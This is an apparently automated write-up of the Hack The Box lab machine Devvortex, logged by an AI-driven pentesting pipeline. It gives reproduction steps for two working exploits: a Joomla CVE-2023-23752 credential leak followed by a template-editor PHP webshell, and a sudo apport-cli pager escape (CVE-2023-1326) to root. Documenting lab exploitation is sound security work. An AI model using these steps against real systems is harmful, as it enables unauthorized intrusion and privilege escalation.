# Devvortex (HTB machine 577)

- **Difficulty** 32 (Easy), Linux
- **Started** 2026-11-26T10:07:42Z, IP `10.129.229.146`
- **ArTeX task** 24
- **User flag** `b86eafd23917444a26ae400a0f7f9691` — accepted
- **Root flag** `95e20918b8b8b64a41eb3155092e4e06` — accepted
- **Outcome** solved

## Captured

- Collector LLM run `20261126T024001Z-8b01caa6` — 150 blobs referencing `10.129.229.146`.
- ArTeX task `24`; local task DB status `done`; collector `dropped=0` recorded for the run.
- Findings:

  - **critical** — Local privilege escalation via sudo apport-cli pager escape (CVE-2023-1326) (finding #44, `authorization_bypass`)
  - **critical** — Joomla 4 unauthenticated config/credential disclosure (CVE-2023-23752) leading to admin login and template PHP RCE (finding #45, `information_disclosure`)

## Evidence-backed expansion

### Enumeration

- Asset: Devvortex, 10.129.229.146 (Linux, Ubuntu 20.04, kernel 5.4.0-167-generic; hostname devvortex). (finding #44)
- Component: apport-cli 2.20.11 (/usr/bin/apport-cli), the version installed by Ubuntu 20.04's apport package. (finding #44)
- Configuration weak point: /etc/sudoers(.d) entry granting logan (ALL : ALL) /usr/bin/apport-cli. (finding #44)
- Vectors/parameters: the -c <crash-file> argument plus the interactive V (View report) choice, which launches the root pager. (finding #44)
- Also relevant to this chain: SSH on port 22 with password auth for logan; the password <password omitted> came from cracking the Joomla bcrypt hash exposed by the separate unauthenticated Joomla API information-disclosure finding (node 327 / finding 45). That is a different root cause and is reported separately — it is a prerequisite of reaching this finding, not part of it. (finding #44)
- Asset: dev.devvortex.htb → 10.129.229.146:80 (nginx/1.18.0 on Ubuntu), Joomla 4 site named “Development”. (finding #45)
- Endpoints: (finding #45)
- GET /api/index.php/v1/config/application?public=true (unauthenticated config disclosure). (finding #45)
- POST /administrator/index.php (login with leaked credentials). (finding #45)
- /administrator/index.php?option=com_templates&view=template&id=223 (cassiopeia template file create/edit, com_templates). (finding #45)
- /templates/cassiopeia/<created>.php (executed webshell). (finding #45)
- Dangerous parameter: public=true on the config API; jform[filename], jform[extension_id], jform[source] in the template editor. (finding #45)

### Attack path

Listed by local ARTEX finding id; each recorded finding supplies its own enumeration scope, path, and reproduction detail.

**Finding #44 (critical, `authorization_bypass`) — Local privilege escalation via sudo apport-cli pager escape (CVE-2023-1326)**
- **Enumeration / affected scope:** (1) Asset: Devvortex, 10.129.229.146 (Linux, Ubuntu 20.04, kernel 5.4.0-167-generic; hostname devvortex). (2) Component: apport-cli 2.20.11 (/usr/bin/apport-cli), the version installed by Ubuntu 20.04's apport package. (3) Configuration weak point: /etc/sudoers(.d) entry granting logan (ALL : ALL) /usr/bin/apport-cli. (4) Vectors/parameters: the -c <crash-file> argument plus the interactive V (View report) choice, which launches the root pager. (5) Also relevant to this chain: SSH on port 22 with password auth for logan; the password <password omitted> came from cracking the Joomla bcrypt hash exposed by the separate unauthenticated Joomla API information-disclosure finding (node 327 / finding 45). That is a different root cause and is reported separately — it is a prerequisite of reaching this finding, not part of it.
- **Attack path:** The unprivileged local account logan (uid 1000) on Devvortex (10.129.229.146) is allowed by sudoers to run /usr/bin/apport-cli as any user ((ALL : ALL)). apport-cli 2.20.11 renders the crash report with less, invoked with the root uid inherited from sudo; the pager's ! escape therefore spawns a root shell. This is CVE-2023-1326 (apport-cli pager/less shell-escape privilege escalation) and it was used to read /root/root.txt (<hex omitted>).
- **Key reproduction steps:** (1) Confirm the sudo grant and the vulnerable version: echo '<password omitted>' | sudo -S -l # ... User logan may run the following commands on devvortex: # (ALL : ALL) /usr/bin/apport-cli # 2.20.11 (2) Create a minimal, attacker-controlled crash report that apport-cli will accept: printf 'ProblemType: Bug\n' > /tmp/c.crash (3) Launch apport-cli through sudo, on that file: # [sudo] password for logan: (enter <password omitted>) (4) At the menu Please choose (S/V/K/I/C): answer V (View report). Do not answer y — that is interpreted as an S/V/K/I/C choice, sends the report and exits. (5) apport-cli now runs less as root on the report; press the pager shell escape: !sh (6) Verify the privilege boundary is gone and read the root-only file: # id uid=0(root) gid=0(root) groups=0(root) # cat /root/root.txt # exit (returns to pager; q quits the pager) Observed negative control, for contrast (same session, after answering y): id → uid=1000(logan), cat /root/root.txt → Permission denied.
- **Outcome / measured impact:** Escalation depth: 100% — id inside the pager-spawned shell returned uid=0(root) gid=0(root) groups=0(root), versus uid=1000(logan) gid=1000(logan) groups=1000(logan) observed for the same session before the exploit (2/2 identities observed, both live). Privileged read proven: 1 of 1 attempted — cat /root/root.txt returned the 32-hex-character flag <hex omitted>; the same command as logan had earlier returned cat: /root/root.txt: Permission denied, so the read is attributable solely to the escalation. Sudo grant scope measured (1 rule): User logan may run the following commands on devvortex: (ALL : ALL) /usr/bin/apport-cli — a single, unbounded sudoers entry; there is no NOEXEC/SETENV restriction and no argument whitelist, so any crash file path can be supplied to -c. Defense blocked: nothing. env_reset, mail_badpass and secure_path are the only sudo defaults present; none of them neutralises a pager shell escape. Payload variant sensitivity: 1 of 2 interactive paths worked — answering y at the S/V/K/I/C prompt uploaded the report instead of opening the pager (0% escalation, id stayed uid=1000); answering V reached the root less and succeeded. This is a usage detail, not a mitigation: the vulnerable path is reachable by anyone who can read the menu. Basis: all figures above are from live execution over SSH (paramiko PTY) against 10.129.229.146 during this engagement; they are not static analysis.

**Finding #45 (critical, `information_disclosure`) — Joomla 4 unauthenticated config/credential disclosure (CVE-2023-23752) leading to admin login and template PHP RCE**
- **Enumeration / affected scope:** (1) Asset: dev.devvortex.htb → 10.129.229.146:80 (nginx/1.18.0 on Ubuntu), Joomla 4 site named “Development”. (2) Endpoints: (3) GET /api/index.php/v1/config/application?public=true (unauthenticated config disclosure). (4) POST /administrator/index.php (login with leaked credentials). (5) /administrator/index.php?option=com_templates&view=template&id=223 (cassiopeia template file create/edit, com_templates). (6) /templates/cassiopeia/<created>.php (executed webshell). (7) Dangerous parameter: public=true on the config API; jform[filename], jform[extension_id], jform[source] in the template editor.
- **Attack path:** The Joomla instance behind http://dev.devvortex.htb/ (10.129.229.146) exposes the unauthenticated Web Services configuration endpoint GET /api/index.php/v1/config/application?public=true (CVE-2023-23752). One anonymous request returns the site's database application configuration, including the plaintext MySQL account lewis:<password omitted>#, database name joomla and table prefix sd4fg_. Those credentials also authenticate to /administrator, where the com_templates editor lets an attacker create an arbitrary .php file inside the active cassiopeia template and write PHP into it, giving remote code execution as the web server user www-data.
- **Key reproduction steps:** (1) # 0) name resolution, since the vhost has no DNS entry # add: 10.129.229.146 dev.devvortex.htb (to /etc/hosts) # or use -H 'Host: dev.devvortex.htb' on every request (as below) # 1) Unauthenticated config disclosure (CVE-2023-23752) curl -s --noproxy '*' -H 'Host: dev.devvortex.htb' \ 'http://10.129.229.146/api/index.php/v1/config/application?public=true' # -> JSON array; extract "user", "password", "db", "dbprefix" # user = lewis , password = <redacted> , db = joomla , dbprefix = sd4fg_ # 2) Confirm admin panel reachable curl -s -o /dev/null -w '%{http_code}\n' --noproxy '*' -H 'Host: dev.devvortex.htb' \ http://10.129.229.146/administrator/ # -> 200 # 3) Log in with the leaked credentials (run the PoC script below, or manually). # NOTE: the login form field is named "passwd", not "password"; a CSRF token # (name="<32 hex>", value="1") taken from the login page must be
- **Outcome / measured impact:** Credential extraction: 6/6 targeted configuration fields returned in the anonymous response (sitename, dbtype, host, user, password, db, dbprefix — 7 values printed, all non-empty). No authentication, cookie or token was required. Admin login: 1/1 successful with the leaked credentials after switching the form field name from password to passwd (Joomla's actual field). Webshell write + execution: 3/3 HTTP steps succeeded — createFile (HTTP 303), template.apply source save (HTTP 303), and first command execution (HTTP 200 with uid=33(www-data) gid=33(www-data) groups=33(www-data)). Post-exploitation commands: 2/3 executed successfully with output captured (id, ls -la /home); cat /home/logan/user.txt returned empty because www-data lacks access to logan's home, confirming the shell ran as www-data and not as logan. Basis: live execution against 10.129.229.146. Version fingerprint of Joomla was not captured verbatim in the trace; the observed API route being present is consistent with the affected 4.0.0–4.2.7 range, but the exact patch level is unverified.

### Privilege escalation

- **Finding #44 (critical) — Local privilege escalation via sudo apport-cli pager escape (CVE-2023-1326):** The unprivileged local account logan (uid 1000) on Devvortex (10.129.229.146) is allowed by sudoers to run /usr/bin/apport-cli as any user ((ALL : ALL)). apport-cli 2.20.11 renders the crash report with less, invoked with the root uid inherited from sudo; the pager's ! escape therefore spawns a root shell. This is CVE-2023-1326 (apport-cli pager/less shell-escape privilege escalation) and it was used to read /root/root.txt (<hex omitted>).
- **Finding #45 (critical) — Joomla 4 unauthenticated config/credential disclosure (CVE-2023-23752) leading to admin login and template PHP RCE:** The Joomla instance behind http://dev.devvortex.htb/ (10.129.229.146) exposes the unauthenticated Web Services configuration endpoint GET /api/index.php/v1/config/application?public=true (CVE-2023-23752). One anonymous request returns the site's database application configuration, including the plaintext MySQL account lewis:<password omitted>#, database name joomla and table prefix sd4fg_. Those credentials also authenticate to /administrator, where the com_templates editor lets an attacker create an arbitrary .php file inside the active cassiopeia template and write PHP into it, giving remote code execution as the web server user www-data.

### Outcome

- Queue state `solved`; retired `true` (`notes/queue.json`, id 577).
- Saved note metadata: user flag present (accepted); root flag present (accepted). Raw flag values remain in `flags.txt`.
- Local ARTEX task DB: `tasks.id=24` has status `done`, completed `2026-11-26T10:19:30.080272+00:00`.
- Findings recorded for this task: 2 (finding IDs #44, #45).

### Source references

- Queue entry: `notes/queue.json` (id 577, slug `devvortex-577`, state `solved`, retired `true`).
- Task record: `data/tasks/24/` (29 files; task name `HTB Devvortex (10.129.229.146)`).
- Local ARTEX task DB findings: #44, #45.
- Captured transcripts: `data/transcripts/conv-45.jsonl`, `data/transcripts/conv-46.jsonl`, `data/transcripts/exp24-planner.jsonl`, `data/transcripts/exp24-worker-i321.jsonl`, `data/transcripts/exp24-worker-i328.jsonl`, `data/transcripts/exp24-worker-i330.jsonl`, `data/transcripts/exp24-worker-i331.jsonl`, `data/transcripts/exp24-worker-i334.jsonl`.
- Collector LLM blobs: run `20261126T024001Z-8b01caa6` — 150 blobs referencing `10.129.229.146`.
- Historical ARTEX run log: `.work/logs/box-577.log` (main checkout).
